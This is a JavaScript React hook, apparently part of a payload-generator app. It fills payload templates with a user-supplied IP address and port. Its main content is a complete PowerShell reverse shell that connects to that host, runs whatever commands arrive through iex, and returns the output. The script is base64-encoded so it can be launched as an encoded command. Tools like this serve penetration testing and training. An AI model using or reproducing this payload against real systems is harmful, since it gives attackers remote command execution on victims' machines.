import { useMemo } from 'react';
import { useAppStore } from '../store/appStore';
import { base64Encode } from '../utils/encoders';

function renderPayload(template, vars = {}) {
  let result = template;
  Object.entries(vars).forEach(([key, value]) => {
    const regex = new RegExp(`\\{\\{${key}\\}\\}`, 'g');
    result = result.replace(regex, value || '');
  });
  return result;
}

function generatePowerShellEncodedPayload(ip, port) {
  const rawCommand = [
    '$client = New-Object System.Net.Sockets.TCPClient("' + ip + '",' + port + ')',
    '$stream = $client.GetStream()',
    '[byte[]]$bytes = 0..65535|%{0}',
    'while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){',
    '  $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)',
    '  $sendback = (iex $data 2>&1 | Out-String)',
    '  $sendback2 = $sendback + "PS " + (pwd).Path + "> "',
    '  $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)',
    '  $stream.Write($sendbyte,0,$sendbyte.Length)',
    '  $stream.Flush()',
    '}',
    '$client.Close()',
  ].join('\n');
  return base64Encode(rawCommand);
}

function generatePayload(payload, vars) {
  if (!payload || !payload.template) return '';
  if (payload.id === 'powershell-encoder') {
    const encodedCmd = generatePowerShellEncodedPayload(vars.ip, vars.port);
    return renderPayload(payload.template, { ...vars, base64_payload: encodedCmd });
  }
  return renderPayload(payload.template, vars);
}

export function usePayloadGenerator(payloadDef) {
  const ip = useAppStore((s) => s.ip);
  const port = useAppStore((s) => s.port);

  const rendered = useMemo(() => {
    if (!payloadDef) return '';
    return generatePayload(payloadDef, { ip, port });
  }, [payloadDef, ip, port]);

  return {
    payload: rendered,
    ip,
    port,
  };
}
